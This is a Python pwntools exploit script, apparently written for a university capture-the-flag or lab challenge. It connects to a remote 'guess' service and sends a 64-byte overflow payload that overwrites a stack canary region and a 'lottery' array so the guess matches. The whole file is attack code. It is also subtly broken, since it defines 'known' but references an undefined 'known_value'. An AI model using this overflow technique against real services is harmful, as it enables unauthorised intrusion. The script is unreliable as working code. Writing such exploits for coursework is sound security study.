from pwn import *

# Configuration
HOST = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25161

if __name__ == '__main__':
    
    io = remote(HOST, PORT)
    io.recvuntil(b'What is your guess: ')
    
    known = b'AAAAAAAA'
    
    guess_buffer = known_value           # [0-7]   Our guess value
    canary_overwrite = b'B' * 4          # [8-11]  Overwrite canary (crash later)
    padding_to_lottery = b'C' * 36       # [12-47] Padding to reach lottery[]
    lottery_overwrite = known_value      # [48-55] Overwrite lottery with known value
    remaining_fill = b'D' * 8            # [56-63] Fill to 64 bytes total
    
    payload = (
        guess_buffer + 
        canary_overwrite + 
        padding_to_lottery + 
        lottery_overwrite + 
        remaining_fill
    )
    
    io.sendline(payload)
    
    try:
        data = io.recvall(timeout=5)
        print(data.decode('latin-1', errors='ignore'))
    except:
        pass
    
    io.close()